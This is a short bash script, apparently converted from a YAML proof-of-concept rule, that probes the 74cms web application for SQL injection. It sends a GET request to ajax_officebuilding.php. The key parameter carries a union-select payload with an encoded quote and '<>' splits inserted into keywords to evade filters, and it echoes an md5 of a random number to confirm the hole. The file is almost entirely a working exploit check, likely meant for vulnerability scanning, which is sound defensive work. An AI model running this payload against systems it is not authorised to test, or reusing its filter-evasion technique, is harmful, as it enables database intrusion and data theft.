#!/bin/bash
# Converted from pocs\74cms-sqli-2.yml

rand=$(( $RANDOM % (210000000 - 200000000) + 200000000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/plus/ajax_officebuilding.php?act=key&key=錦%27%20a<>nd%201=2%20un<>ion%20sel<>ect%201,2,3,md5($rand),5,6,7,8,9%23"
